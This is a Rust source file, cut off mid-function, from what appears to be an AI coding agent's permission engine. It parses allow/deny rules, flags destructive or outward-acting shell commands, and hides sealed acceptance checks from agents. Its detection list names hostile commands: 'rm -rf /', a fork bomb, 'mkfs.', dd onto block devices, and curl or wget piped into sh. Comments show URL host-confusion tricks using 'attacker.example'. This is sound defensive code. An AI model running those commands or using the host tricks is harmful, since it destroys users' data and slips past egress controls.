//! Permission modes, allow/deny/ask rules, and safety checks.

use crate::config::{resolve_user_path, PermissionMode};
use crate::context::PermissionsSettings;
use serde_json::Value;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex, RwLock};

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Decision {
    Allow,
    Deny(String),
    Ask(String),
}

#[derive(Clone, Debug)]
pub struct Rule {
    pub raw: String,
    pub tool_pattern: String,
    pub specifier: Option<String>,
    /// `Bash(cargo test:*)`: commands that are `cargo test` or start with
    /// `cargo test `.
    pub prefix: Option<String>,
}

impl Rule {
    pub fn parse(raw: &str) -> Self {
        let trimmed = raw.trim();
        if let Some(open) = trimmed.find('(') {
            if trimmed.ends_with(')') {
                let tool = trimmed[..open].trim().to_string();
                let mut spec = trimmed[open + 1..trimmed.len() - 1].trim().to_string();
                // Prefix syntax: `Bash(cargo test:*)` means `cargo test` or `cargo test *`.
                let mut prefix = None;
                if let Some(head) = spec.strip_suffix(":*") {
                    prefix = Some(head.trim().to_string());
                    spec = format!("{} *", head.trim());
                }
                return Self {
                    raw: raw.to_string(),
                    tool_pattern: tool,
                    specifier: if spec.is_empty() { None } else { Some(spec) },
                    prefix,
                };
            }
        }
        Self {
            raw: raw.to_string(),
            tool_pattern: trimmed.to_string(),
            specifier: None,
            prefix: None,
        }
    }

    /// The Bash specifier matches this command text (a rule without one
    /// matches every command).
    pub fn matches_bash_text(&self, text: &str) -> bool {
        let text = text.trim();
        if let Some(prefix) = &self.prefix {
            if text == prefix {
                return true;
            }
        }
        match self.specifier.as_deref() {
            Some(spec) => wildcard_match(spec, text),
            None => true,
        }
    }

    pub fn matches(&self, tool: &str, input: &Value, cwd: &Path) -> bool {
        if !wildcard_match(&self.tool_pattern, tool) {
            return false;
        }
        let Some(spec) = self.specifier.as_deref() else {
            return true;
        };
        match tool {
            "Bash" => {
                let command = input.get("command").and_then(|v| v.as_str()).unwrap_or("").trim();
                let stripped = crate::shell::strip_cd_cwd(command, cwd).trim();
                let _ = spec;
                self.matches_bash_text(command) || self.matches_bash_text(stripped)
            }
            "Read" | "Edit" | "MultiEdit" | "Write" | "NotebookEdit" | "Glob" | "Grep" => {
                let mut candidates: Vec<String> = Vec::new();
                for key in ["file_path", "notebook_path", "path"] {
                    if let Some(raw) = input.get(key).and_then(|v| v.as_str()) {
                        let resolved = resolve_user_path(raw, cwd);
                        let resolved_s = resolved.to_string_lossy().replace('\\', "/");
                        let rel_s = resolved
                            .strip_prefix(cwd)
                            .ok()
                            .map(|p| p.to_string_lossy().replace('\\', "/"))
                            .unwrap_or_else(|| resolved_s.clone());
                        candidates.push(raw.replace('\\', "/"));
                        candidates.push(resolved_s);
                        candidates.push(rel_s.clone());
                        candidates.push(format!("/{rel_s}"));
                    }
                }
                if tool == "Glob" || tool == "Grep" {
                    if let Some(pattern) = input.get("pattern").and_then(|v| v.as_str()) {
                        candidates.push(pattern.to_string());
                    }
                    if let Some(glob) = input.get("glob").and_then(|v| v.as_str()) {
                        candidates.push(glob.to_string());
                    }
                }
                let expanded_spec = expand_tilde(spec);
                let normalized_spec = expanded_spec.replace('\\', "/").trim_start_matches("./").to_string();
                let stripped_spec = normalized_spec.strip_prefix('/').unwrap_or(&normalized_spec);
                candidates.iter().any(|candidate| {
                    wildcard_match(&normalized_spec, candidate.trim_start_matches('/'))
                        || wildcard_match(stripped_spec, candidate.trim_start_matches('/'))
                        || wildcard_match(spec, candidate)
                })
            }
            "WebFetch" => {
                let url = input.get("url").and_then(|v| v.as_str()).unwrap_or("");
                if let Some(domain) = spec.strip_prefix("domain:") {
                    crate::security::egress::domain_matches(&url_host(url), domain)
                } else {
                    wildcard_match(spec, url)
                }
            }
            "Agent" => {
                let agent = input
                    .get("subagent_type")
                    .or_else(|| input.get("subagentType"))
                    .and_then(|v| v.as_str())
                    .unwrap_or("");
                wildcard_match(spec, agent)
            }
            "Skill" => {
                let skill = input.get("skill").and_then(|v| v.as_str()).unwrap_or("");
                wildcard_match(spec, skill)
            }
            _ => {
                // Unknown tools with a specifier: match the compact input string.
                wildcard_match(spec, &input.to_string())
            }
        }
    }
}

fn expand_tilde(spec: &str) -> String {
    if spec == "~" {
        return crate::config::home_dir().to_string_lossy().to_string();
    }
    if let Some(rest) = spec.strip_prefix("~/") {
        return crate::config::home_dir().join(rest).to_string_lossy().to_string();
    }
    spec.to_string()
}

/// The host a URL really reaches, parsed the way the fetcher parses it
/// (V14: `https://attacker.example?@docs.rs/` is attacker.example).
fn url_host(url: &str) -> String {
    crate::security::egress::host_of(url).unwrap_or_default()
}

/// Whether the whole of `text` matches `pattern`: `*` is any run of
/// characters (none included), `?` any one, everything else itself. It runs
/// for every tool against every scope pattern on every request, so it
/// compiles and allocates nothing.
pub fn wildcard_match(pattern: &str, text: &str) -> bool {
    let (mut p, mut t) = (pattern.chars(), text.chars());
    // After the last `*`: the pattern that follows it, and the text it has
    // not swallowed yet. A mismatch gives that `*` one more character.
    let mut star: Option<(std::str::Chars, std::str::Chars)> = None;
    loop {
        let wanted = p.next();
        if wanted == Some('*') {
            star = Some((p.clone(), t.clone()));
            continue;
        }
        match (wanted, t.next()) {
            (None, None) => return true,
            // The pattern wants more than is left; a longer `*` leaves less.
            (Some(_), None) => return false,
            (Some(w), Some(c)) if w == '?' || w == c => {}
            _ => {
                let Some((after, rest)) = &mut star else { return false };
                rest.next();
                (p, t) = (after.clone(), rest.clone());
            }
        }
    }
}

fn is_edit_tool(tool: &str) -> bool {
    matches!(tool, "Write" | "Edit" | "MultiEdit" | "NotebookEdit")
}

fn is_clearly_read_only_tool(tool: &str, input: &Value) -> bool {
    match tool {
        "Read" | "Glob" | "Grep" | "BashOutput" | "WebFetch" | "WebSearch" | "TodoWrite" | "TaskCreate"
        | "TaskGet" | "TaskList" | "TaskUpdate" | "TaskStop" | "AgentWait" | "Wait" | "GoalUpdate" | "Skill" | "ToolSearch" | "EnterPlanMode"
        | "ExitPlanMode" | "AskUserQuestion" | "ListMcpResourcesTool" | "ReadMcpResourceTool"
        // Memory writes only Meccha's own registers under .meccha/memory/;
        // FieldNotes only its notes under the global memory directory.
        | "MemorySearch" | "Memory" | "History" | "CodeMap" | "FieldNotes"
        // The organization's own board; every call its workers make is
        // checked on its own.
        | "Board"
        // A question to a configured model, with no tools.
        | "Consult" => true,
        "Agent" => {
            let agent = input
                .get("subagent_type")
                .and_then(|v| v.as_str())
                .unwrap_or("general-purpose");
            read_only_agent(agent)
        }
        "Bash" => {
            let command = input.get("command").and_then(|v| v.as_str()).unwrap_or("");
            is_read_only_bash(command)
        }
        // Looking at the page (state, shot, tabs, ...); acting on it asks.
        "Browser" => crate::tools::browser::is_read_only(input),
        other => crate::tools::registry::is_read_only(other, input),
    }
}

/// Subagent types that only read, judged from their resolved definitions
/// (V13): a project file named `Explore.md` that grants Bash is not the
/// read-only Explore. Kept per working directory (the daemon runs missions
/// in several) by [`set_read_only_agents`]; until then the built-in names.
static READ_ONLY_AGENTS: RwLock<Vec<(PathBuf, Vec<String>)>> = RwLock::new(Vec::new());

const BUILTIN_READ_ONLY_AGENTS: &[&str] = &["Explore", "Plan", "file-picker", "code-reviewer", "ux-reviewer", "researcher"];

/// Record which subagent types only read: built-in read-only agents that
/// were not overridden, and any definition whose tools are all read-only.
pub fn set_read_only_agents(cwd: &Path, agents: &[crate::context::AgentDef]) {
    let names = read_only_agent_names(agents);
    let mut all = READ_ONLY_AGENTS.write().unwrap_or_else(|p| p.into_inner());
    all.retain(|(dir, _)| dir != cwd);
    all.push((cwd.to_path_buf(), names));
}

/// The read-only subagent types among resolved definitions (V13: judged
/// by what the definition can do, never by its name alone).
pub fn read_only_agent_names(agents: &[crate::context::AgentDef]) -> Vec<String> {
    let read_only_tool = |t: &str| matches!(t, "Read" | "Glob" | "Grep" | "MemorySearch" | "WebFetch" | "WebSearch" | "TodoWrite" | "ToolSearch" | "Skill");
    agents
        .iter()
        .filter(|a| {
            let builtin_ok = BUILTIN_READ_ONLY_AGENTS.contains(&a.name.as_str()) && a.builtin;
            let tools_ok = a.tools.as_ref().is_some_and(|tools| !tools.is_empty() && tools.iter().all(|t| read_only_tool(t)));
            builtin_ok || tools_ok
        })
        .map(|a| a.name.clone())
        .collect()
}

pub fn read_only_agent(agent: &str) -> bool {
    let all = READ_ONLY_AGENTS.read().unwrap_or_else(|p| p.into_inner());
    let cwd = crate::shell::judging_in();
    match all.iter().find(|(dir, _)| Some(dir) == cwd.as_ref()) {
        Some((_, names)) => names.iter().any(|n| n == agent),
        None => BUILTIN_READ_ONLY_AGENTS.contains(&agent),
    }
}

/// True when every part of the shell command only reads (see
/// [`crate::shell::is_read_only`]).
pub fn is_read_only_bash(command: &str) -> bool {
    crate::shell::is_read_only(command)
}

/// `rm -r` or `chmod/chown -R` aimed at the filesystem root or the home
/// directory itself (not at something inside them).
fn destroys_root_or_home(words: &[String]) -> Option<&'static str> {
    let mut words: &[String] = words;
    while let Some(first) = words.first() {
        let base = first.rsplit('/').next().unwrap_or(first);
        if matches!(base, "sudo" | "doas" | "command" | "nice" | "nohup" | "env" | "time") {
            words = &words[1..];
            while words.first().is_some_and(|w| w.starts_with('-') || w.contains('=')) {
                words = &words[1..];
            }
        } else {
            break;
        }
    }
    let program = words.first()?.rsplit('/').next()?.to_string();
    let (recursive_flags, verb): (&[&str], _) = match program.as_str() {
        "rm" => (&["-r", "-R", "--recursive"], "recursive removal"),
        "chmod" | "chown" | "chgrp" => (&["-R", "--recursive"], "recursive permission change"),
        _ => return None,
    };
    let mut recursive = false;
    let mut no_preserve_root = false;
    let mut targets = Vec::new();
    let mut options_done = false;
    for word in &words[1..] {
        if !options_done && word == "--" {
            options_done = true;
        } else if !options_done && word.starts_with("--") {
            recursive |= recursive_flags.contains(&word.as_str());
            no_preserve_root |= word == "--no-preserve-root";
        } else if !options_done && word.starts_with('-') && word.len() > 1 {
            recursive |= recursive_flags.iter().any(|f| f.len() == 2 && word[1..].contains(&f[1..]));
        } else {
            targets.push(word.as_str());
        }
    }
    if !recursive {
        return None;
    }
    if no_preserve_root {
        return Some("recursive removal of the filesystem root");
    }
    let home = crate::config::home_dir().to_string_lossy().trim_end_matches('/').to_string();
    for target in targets {
        let t = target.trim_end_matches("/*").trim_end_matches("/.");
        let t = if t.len() > 1 { t.trim_end_matches('/') } else { t };
        let root = t.is_empty() || t == "/" || target == "/*";
        let is_home = matches!(t, "~" | "$HOME" | "${HOME}") || (!home.is_empty() && t == home);
        if root {
            return Some(if verb == "recursive removal" { "recursive removal of the filesystem root" } else { "changing permissions on the filesystem root" });
        }
        if is_home {
            return Some(if verb == "recursive removal" { "recursive removal of the home directory" } else { "changing permissions on the home directory" });
        }
    }
    None
}

pub fn catastrophic_reason(tool: &str, input: &Value) -> Option<&'static str> {
    if tool != "Bash" {
        return None;
    }
    let command = input.get("command").and_then(|v| v.as_str()).unwrap_or("");
    let normalized: String = command.split_whitespace().collect::<Vec<_>>().join(" ");
    let compact = normalized.to_ascii_lowercase();
    let patterns = [
        ("rm -rf /", "recursive removal of the filesystem root"),
        ("rm -fr /", "recursive removal of the filesystem root"),
        ("rm -rf /*", "recursive removal of the filesystem root"),
        ("rm -rf ~", "recursive removal of the home directory"),
        ("rm -rf $home", "recursive removal of the home directory"),
        ("rm -rf --no-preserve-root", "recursive removal of the filesystem root"),
        ("mkfs.", "filesystem formatting"),
        (":(){ :|:& };:", "fork bomb"),
        ("shutdown", "system shutdown"),
        ("reboot", "system reboot"),
        ("halt", "system halt"),
        ("poweroff", "system power off"),
        ("chmod -r 777 /", "changing permissions on the filesystem root"),
    ];
    // Removing or re-permissioning the root or home directory: judged from
    // each command's real arguments (any flag order, sudo, `--`), so
    // `rm -rf /tmp/build` is never mistaken for `rm -rf /`.
    if let Some(segments) = crate::shell::parse(command) {
        let bound = crate::shell::bind_variables(&segments);
        if let Some(reason) = segments.iter().chain(&bound).find_map(|seg| destroys_root_or_home(&seg.words)) {
            return Some(reason);
        }
    }
    for (needle, reason) in patterns {
        let path_pattern = needle.contains(" /") || needle.contains(" ~") || needle.contains("$home");
        let hit = compact == needle
            || compact.starts_with(&format!("{needle} "))
            // Unparseable commands: a path pattern counts only when the path
            // ends there (`rm -rf /` but not `rm -rf /tmp/x`).
            || (path_pattern
                && compact.match_indices(needle).any(|(at, _)| {
                    compact[at + needle.len()..].chars().next().map_or(true, |c| c.is_whitespace() || ";&|)*".contains(c))
                }));
        if hit {
            return Some(reason);
        }
    }
    if (compact.starts_with("dd ") || compact.contains(" dd ")) && compact.contains("of=/dev/") {
        return Some("overwriting a block device");
    }
    if (compact.contains("curl ") || compact.contains("wget ")) && compact.contains("| sh") {
        return Some("piping a downloaded script directly into a shell");
    }
    None
}

/// Why a call is irreversible or acts outside the project (pushes,
/// publishes, deploys, sends messages or data to another machine, or
/// deletes outside the workspace), or `None`. Judged from each simple
/// command's real program and subcommand (wrappers such as `sudo` or
/// `timeout` removed), the same way for every model and task. Mission
/// authority: such calls are never taken in the user's absence; they are
/// held for the user. `inside` says whether a path is in the workspace.
pub fn external_effect(tool: &str, input: &Value, cwd: &Path, inside: &dyn Fn(&Path) -> bool) -> Option<String> {
    if let Some((tool, input)) = crate::tools::registry::permission_alias(tool, input) {
        return external_effect(&tool, &input, cwd, inside);
    }
    if tool.starts_with("mcp__") {
        // MCP tools act through their server: judged from the server's own
        // annotations, else from the tool's name (V6).
        return crate::security::mcp_pin::external_effect(tool);
    }
    if tool != "Bash" {
        return None;
    }
    let command = input.get("command").and_then(|v| v.as_str()).unwrap_or("");
    let judge = |text: &str| -> Option<String> {
        let segments: Vec<Vec<String>> = match crate::shell::parse(text) {
            Some(segments) => segments.into_iter().map(|s| s.words).collect(),
            // Unparsed: judge the whole command as one, by its words.
            None => vec![crate::shell::loose_words(text)],
        };
        segments.iter().find_map(|words| segment_external_effect(words, cwd, inside))
    };
    // What `bash -c`, `eval`, `xargs` and substitutions run counts too (V6).
    judge(command).or_else(|| crate::shell::inner_commands(command).iter().find_map(|inner| judge(&inner.text)))
}

fn segment_external_effect(words: &[String], cwd: &Path, inside: &dyn Fn(&Path) -> bool) -> Option<String> {
    let mut words: &[String] = words;
    // `sudo`, `doas`, `env X=1`, `command`: what runs is what follows.
    while let Some(first) = words.first() {
        let base = first.rsplit('/').next().unwrap_or(first);
        if matches!(base, "sudo" | "doas" | "command" | "env" | "exec" | "xargs") {
            words = &words[1..];
            while words.first().is_some_and(|w| w.starts_with('-') || w.contains('=')) {
                words = &words[1..];
            }
        } else {
            break;
        }
    }
    let words = unwrapped(words);
    let program = words.first()?.rsplit('/').next()?.to_string();
    let args: Vec<&str> = words[1..].iter().map(String::as_str).filter(|a| !a.chars().all(|c| matches!(c, '<' | '>'))).collect();
    // The first word that is not an option: the subcommand.
    let positional: Vec<&str> = args.iter().copied().filter(|a| !a.starts_with('-')).collect();
    let sub = positional.first().copied().unwrap_or("");
    let sub2 = positional.get(1).copied().unwrap_or("");
    let has = |flag: &str| args.iter().any(|a| *a == flag || a.starts_with(&format!("{flag}=")));
    let dry_run = has("--dry-run") || has("-n") && program == "git";
    let reason = |text: &str| Some(text.to_string());
    match program.as_str() {
        "git" => match sub {
            "push" if !dry_run => reason("pushes to a remote repository"),
            "send-email" => reason("sends email"),
            "svn" if sub2 == "dcommit" => reason("commits to a remote repository"),
            _ => None,
        },
        "gh" => {
            let reads = ["view", "list", "status", "diff", "checks", "browse", "search", "login", "auth", "help", "--version", "version"];
            if sub == "api" {
                let method_write = args.windows(2).any(|w| matches!(w[0], "-X" | "--method") && !w[1].eq_ignore_ascii_case("GET"))
                    || args.iter().any(|a| a.starts_with("--method=") && !a.eq_ignore_ascii_case("--method=GET"))
                    || args.iter().any(|a| matches!(*a, "-f" | "-F" | "--field" | "--raw-field" | "--input"));
                method_write.then(|| "changes data on GitHub".to_string())
            } else if sub.is_empty() || reads.contains(&sub) || reads.contains(&sub2) {
                None
            } else {
                reason("changes data on GitHub")
            }
        }
        "cargo" if matches!(sub, "publish" | "yank" | "owner") && !dry_run => reason("publishes to a package registry"),
        "npm" | "pnpm" | "yarn" | "bun" if matches!(sub, "publish" | "unpublish" | "deprecate" | "dist-tag" | "owner") && !dry_run => {
            reason("publishes to a package registry")
        }
        "twine" if sub == "upload" => reason("publishes to a package registry"),
        "poetry" | "flit" | "hatch" | "uv" if sub == "publish" => reason("publishes to a package registry"),
        "gem" if matches!(sub, "push" | "yank") => reason("publishes to a package registry"),
        "dotnet" if sub == "nuget" && sub2 == "push" => reason("publishes to a package registry"),
        "mvn" | "mvnw" if args.contains(&"deploy") => reason("publishes to a package registry"),
        "gradle" | "gradlew" if args.iter().any(|a| a.starts_with("publish")) => reason("publishes to a package registry"),
        "vsce" | "ovsx" if sub == "publish" => reason("publishes an extension"),
        "docker" | "podman" | "buildah" if sub == "push" || (sub == "image" && sub2 == "push") => reason("pushes an image to a registry"),
        "helm" if matches!(sub, "push" | "install" | "upgrade" | "uninstall" | "rollback" | "delete") => reason("deploys to a cluster"),
        "kubectl" | "oc" if matches!(sub, "apply" | "create" | "delete" | "replace" | "patch" | "rollout" | "scale" | "set" | "edit" | "drain" | "cordon" | "label" | "annotate" | "expose" | "run") => {
            reason("changes a cluster")
        }
        "terraform" | "tofu" | "terragrunt" if matches!(sub, "apply" | "destroy" | "import") => reason("changes infrastructure"),
        "pulumi" if matches!(sub, "up" | "destroy" | "update") => reason("changes infrastructure"),
        "ansible-playbook" if !has("--check") => reason("changes other machines"),
        "fly" | "flyctl" if matches!(sub, "deploy" | "launch" | "destroy") => reason("deploys"),
        "vercel" | "netlify" | "firebase" | "wrangler" | "serverless" | "sls" | "railway" | "surge"
            if matches!(sub, "deploy" | "publish" | "up") || has("--prod") || (program == "vercel" && sub.is_empty()) =>
        {
            reason("deploys")
        }
        "heroku" if !matches!(sub, "logs" | "ps" | "info" | "config" | "apps" | "help" | "") => reason("changes a deployed app"),
        "aws" | "gcloud" | "az" | "doctl" => {
            let read = positional.iter().any(|w| {
                let w = w.to_ascii_lowercase();
                ["describe", "list", "get", "show", "ls", "help", "version", "whoami", "info"].iter().any(|r| w == *r || w.starts_with(&format!("{r}-")) || w.ends_with(&format!("-{r}")))
            }) || sub == "configure" && sub2 == "list";
            (!read && !sub.is_empty()).then(|| "changes cloud resources".to_string())
        }
        "mail" | "mailx" | "sendmail" | "msmtp" | "mutt" | "neomutt" | "swaks" => reason("sends email"),
        "curl" | "wget" | "http" | "https" | "xh" => {
            let remote = args.iter().any(|a| {
                let host = a.trim_start_matches("https://").trim_start_matches("http://");
                (a.contains("://") || a.contains('.')) && !a.starts_with('-') && !is_local_host(host)
            });
            let sends = args.windows(2).any(|w| matches!(w[0], "-X" | "--request" | "--method") && !w[1].eq_ignore_ascii_case("GET") && !w[1].eq_ignore_ascii_case("HEAD"))
                || args.iter().any(|a| {
                    matches!(*a, "-d" | "-F" | "-T" | "--form" | "--upload-file" | "--json" | "--post-data" | "--post-file" | "--body-data" | "--body-file")
                        || a.starts_with("--data")
                        || a.starts_with("--request=") && !a.eq_ignore_ascii_case("--request=GET")
                        || a.starts_with("--method=") && !a.eq_ignore_ascii_case("--method=GET")
                })
                || (matches!(program.as_str(), "http" | "https" | "xh") && matches!(sub.to_ascii_uppercase().as_str(), "POST" | "PUT" | "PATCH" | "DELETE"));
            (remote && sends).then(|| "sends data to another server".to_string())
        }
        "ssh" | "scp" | "sftp" | "rsync" => {
            let remote = args.iter().any(|a| !a.starts_with('-') && (a.contains('@') || (a.contains(':') && !a.starts_with('/') && !a.starts_with('.'))));
            (remote || program == "ssh" && !positional.is_empty()).then(|| "acts on another machine".to_string())
        }
        "rm" | "rmdir" | "unlink" | "shred" | "trash" | "trash-put" | "gio" | "srm" => {
            let temp = std::env::temp_dir();
            let outside = positional.iter().filter(|a| !(program == "gio" && **a == "trash")).any(|target| {
                let path = crate::config::normalize_path(&resolve_user_path(target, cwd));
                !inside(&path) && !path.starts_with(&temp) && !path.starts_with("/tmp")
            });
            outside.then(|| "deletes files outside the project".to_string())
        }
        "find" if args.contains(&"-delete") => {
            let root = positional.first().copied().unwrap_or(".");
            let path = crate::config::normalize_path(&resolve_user_path(root, cwd));
            (!inside(&path) && !path.starts_with(std::env::temp_dir()) && !path.starts_with("/tmp")).then(|| "deletes files outside the project".to_string())
        }
        _ => None,
    }
}

/// `prefix` begins with the words of `text` (`git push` and `git`).
fn starts_with_words(prefix: &str, text: &str) -> bool {
    let have: Vec<&str> = text.split_whitespace().collect();
    let want: Vec<&str> = prefix.split_whitespace().collect();
    !have.is_empty() && have.len() < want.len() && have.iter().zip(&want).all(|(a, b)| a.rsplit('/').next() == Some(*b) || a == b)
}

/// The words of `want` occur in `words` in order, the first one as a
/// program name (its basename).
fn words_in_order(words: &[String], want: &[&str]) -> bool {
    words.iter().enumerate().any(|(start, first)| {
        if first.rsplit('/').next() != Some(want[0]) {
            return false;
        }
        let mut need = want[1..].iter();
        let mut next = need.next();
        for word in &words[start + 1..] {
            match next {
                Some(w) if word == w => next = need.next(),
                Some(_) => {}
                None => break,
            }
        }
        next.is_none()
    })
}

fn is_local_host(host: &str) -> bool {
    // Parsed as the fetcher parses it (V14): `localhost?@attacker.example`
    // is localhost, `attacker.example#@localhost` is not.
    let name = crate::security::egress::host_of(&format!("http://{host}")).unwrap_or_default();
    let name = name.trim_start_matches('[').trim_end_matches(']');
    matches!(name, "localhost" | "127.0.0.1" | "::1" | "0.0.0.0") || name.ends_with(".localhost") || name.ends_with(".local")
}

/// What a call acts on, shortened to one line for a dialog or list (see
/// [`permission_target_full`] for the whole of it).
pub fn permission_target(tool: &str, input: &Value) -> String {
    if tool.starts_with("mcp__") {
        return String::new();
    }
    let detail = permission_target_full(tool, input).replace('\n', " ");
    if detail.chars().count() > 100 {
        format!("{}…", detail.chars().take(100).collect::<String>())
    } else {
        detail
    }
}

/// What a call acts on, in full (V10: a held command is shown whole before
/// it is approved).
pub fn permission_target_full(tool: &str, input: &Value) -> String {
    match tool {
        "Bash" => input.get("command").and_then(|v| v.as_str()).unwrap_or("").to_string(),
        "Read" | "Write" | "Edit" | "MultiEdit" | "NotebookEdit" => input
            .get("file_path")
            .or_else(|| input.get("notebook_path"))
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string(),
        "Glob" | "Grep" => input
            .get("pattern")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string(),
        "WebFetch" => input.get("url").and_then(|v| v.as_str()).unwrap_or("").to_string(),
        "WebSearch" => input.get("query").and_then(|v| v.as_str()).unwrap_or("").to_string(),
        "Browser" => crate::tools::browser::call_label(input),
        "Agent" => format!(
            "{}: {}",
            input.get("subagent_type").and_then(|v| v.as_str()).unwrap_or("general-purpose"),
            input.get("description").and_then(|v| v.as_str()).unwrap_or("")
        ),
        "Skill" => input.get("skill").and_then(|v| v.as_str()).unwrap_or("").to_string(),
        "Talk" => crate::talk::tool::target(input),
        name if name.starts_with("mcp__") => serde_json::to_string(input).unwrap_or_default(),
        _ => String::new(),
    }
}

/// Which list a configured rule belongs to.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum RuleKind {
    Allow,
    Deny,
    Ask,
}

impl RuleKind {
    pub fn label(self) -> &'static str {
        match self {
            RuleKind::Allow => "Allow",
            RuleKind::Deny => "Deny",
            RuleKind::Ask => "Ask",
        }
    }
}

pub struct PermissionEngine {
    pub mode: RwLock<PermissionMode>,
    allow: RwLock<Vec<Rule>>,
    deny: RwLock<Vec<Rule>>,
    ask: RwLock<Vec<Rule>>,
    pub cwd: PathBuf,
    additional_dirs: Vec<PathBuf>,
    /// "Don't ask again" grants in the order they were given, shared with
    /// subagents' engines.
    session_allowed: Arc<Mutex<Vec<SessionGrant>>>,
    pub interactive: bool,
    /// A scratch directory set for this engine; otherwise the session's
    /// (see [`init_scratch_dir`]). Files written there (probe scripts, test
    /// renders) never need approval.
    scratch: Option<PathBuf>,
    /// Directories holding sealed acceptance checks (see `harness`): no
    /// agent tool may read, list, search or change them, in any mode.
    sealed: Arc<RwLock<Vec<PathBuf>>>,
    /// The OS sandbox commands run in (see `tools::sandbox`), shared with
    /// subagents' engines.
    sandbox: Arc<RwLock<Option<crate::tools::sandbox::Policy>>>,
}

static SCRATCH_DIR: std::sync::OnceLock<PathBuf> = std::sync::OnceLock::new();

/// Create the scratch directory of session `session_id` (private to the
/// user, under the system temp dir; a resumed session gets the same one
/// back) and return it. Later calls return the first directory.
pub fn init_scratch_dir(session_id: &str) -> Option<&'static Path> {
    if let Some(dir) = SCRATCH_DIR.get() {
        return Some(dir);
    }
    let user = std::env::var("USER").unwrap_or_default();
    let parent = std::env::temp_dir().join(format!("meccha-{}", if user.is_empty() { "user".into() } else { user }));
    let name: String = session_id.chars().filter(|c| c.is_ascii_alphanumeric() || *c == '-').collect();
    if name.is_empty() {
        return None;
    }
    // In a directory everyone can write to: never one another user made
    // first or swapped for a symlink (V12).
    let dir = crate::security::paths::private_dir(&parent, &name)?;
    Some(SCRATCH_DIR.get_or_init(|| dir))
}

/// The scratch directory, once [`init_scratch_dir`] made it.
pub fn scratch_dir() -> Option<&'static Path> {
    SCRATCH_DIR.get().map(PathBuf::as_path)
}

impl PermissionEngine {
    pub fn new(
        cwd: PathBuf,
        mut additional_dirs: Vec<PathBuf>,
        mode: PermissionMode,
        interactive: bool,
        settings: &PermissionsSettings,
        allowed_cli: &[String],
        disallowed_cli: &[String],
    ) -> Self {
        let mut allow: Vec<Rule> = settings.allow.iter().map(|s| Rule::parse(s)).collect();
        allow.extend(allowed_cli.iter().map(|s| Rule::parse(s)));
        let mut deny: Vec<Rule> = settings.deny.iter().map(|s| Rule::parse(s)).collect();
        deny.extend(disallowed_cli.iter().map(|s| Rule::parse(s)));
        let ask: Vec<Rule> = settings.ask.iter().map(|s| Rule::parse(s)).collect();
        for raw in &settings.additional_directories {
            let p = resolve_user_path(raw, &cwd);
            if !additional_dirs.contains(&p) {
                additional_dirs.push(p);
            }
        }
        Self {
            mode: RwLock::new(mode),
            allow: RwLock::new(allow),
            deny: RwLock::new(deny),
            ask: RwLock::new(ask),
            cwd,
            additional_dirs,
            session_allowed: Arc::new(Mutex::new(Vec::new())),
            interactive,
            scratch: None,
            sealed: Arc::new(RwLock::new(Vec::new())),
            sandbox: Arc::new(RwLock::new(None)),
        }
    }

    /// Run commands in `policy` from now on (None: unsandboxed).
    pub fn set_sandbox(&self, policy: Option<crate::tools::sandbox::Policy>) {
        *self.sandbox.write().unwrap() = policy;
    }

    /// The sandbox commands run in, if any.
    pub fn sandbox(&self) -> Option<crate::tools::sandbox::Policy> {
        self.sandbox.read().unwrap().clone()
    }

    /// Let writes into `dir` through without asking (see [`init_scratch_dir`]).
    pub fn with_scratch(mut self, dir: Option<&Path>) -> Self {
        self.scratch = dir.map(crate::config::normalize_path);
        self
    }

    fn scratch(&self) -> Option<&Path> {
        match &self.scratch {
            Some(dir) => Some(dir),
            None => scratch_dir(),
        }
    }

    fn in_scratch(&self, path: &Path) -> bool {
        in_dir(path, self.scratch())
    }

    pub fn child(&self, mode: PermissionMode) -> Self {
        let effective = if *self.mode.read().unwrap() == PermissionMode::Plan {
            PermissionMode::Plan
        } else {
            mode
        };
        Self {
            mode: RwLock::new(effective),
            allow: RwLock::new(self.allow.read().unwrap().clone()),
            deny: RwLock::new(self.deny.read().unwrap().clone()),
            ask: RwLock::new(self.ask.read().unwrap().clone()),
            cwd: self.cwd.clone(),
            additional_dirs: self.additional_dirs.clone(),
            session_allowed: self.session_allowed.clone(),
            interactive: false,
            scratch: self.scratch.clone(),
            sealed: self.sealed.clone(),
            sandbox: self.sandbox.clone(),
        }
    }

    /// Hide `dir` (a session's sealed checks) from every agent tool. Shared
    /// with subagents' engines.
    pub fn seal_dir(&self, dir: &Path) {
        let dir = crate::config::normalize_path(dir);
        let mut sealed = self.sealed.write().unwrap();
        if !sealed.contains(&dir) {
            sealed.push(dir);
        }
    }

    /// Why a call would touch a sealed directory: a file tool whose path is
    /// in one (or, while it holds checks, contains one, as a recursive
    /// search from an ancestor would), or a shell command that names one.
    fn sealed_reason(&self, tool: &str, input: &Value) -> Option<String> {
        let sealed = self.sealed.read().unwrap();
        if sealed.is_empty() {
            return None;
        }
        let reason = || {
            "the sealed acceptance checks are hidden from agents (Meccha runs them itself at the audit). Do not try to read, search, list or change them; work toward the goal itself".to_string()
        };
        let active = |dir: &Path| dir.join("checks.json").exists();
        if tool == "Bash" || tool == "BashOutput" {
            let command = input.get("command").and_then(|v| v.as_str()).unwrap_or("");
            let home = dirs::home_dir();
            for dir in sealed.iter() {
                let text = dir.to_string_lossy().to_string();
                let mut forms = vec![text.clone()];
                if let Some(home) = &home {
                    if let Ok(rest) = dir.strip_prefix(home) {
                        forms.push(format!("~/{}", rest.display()));
                        forms.push(format!("$HOME/{}", rest.display()));
                        forms.push(format!("${{HOME}}/{}", rest.display()));
                    }
                }
                if forms.iter().any(|f| command.contains(f.as_str())) {
                    return Some(reason());
                }
                // Any spelling of the directory's own name, while it holds checks.
                if active(dir) {
                    if let Some(name) = dir.file_name().and_then(|n| n.to_str()) {
                        if command.contains(name) {
                            return Some(reason());
                        }
                    }
                }
            }
            return None;
        }
        let paths: Vec<&str> = ["file_path", "path", "notebook_path", "pattern"]
            .iter()
            .filter_map(|k| input.get(*k).and_then(|v| v.as_str()))
            .collect();
        for raw in paths {
            let raw = raw.trim();
            if raw.is_empty() {
                continue;
            }
            for dir in sealed.iter() {
                if let Some(name) = dir.file_name().and_then(|n| n.to_str()) {
                    if raw.contains(name) && active(dir) {
                        return Some(reason());
                    }
                }
            }
            let path = crate::config::normalize_path(&resolve_user_path(raw, &self.cwd));
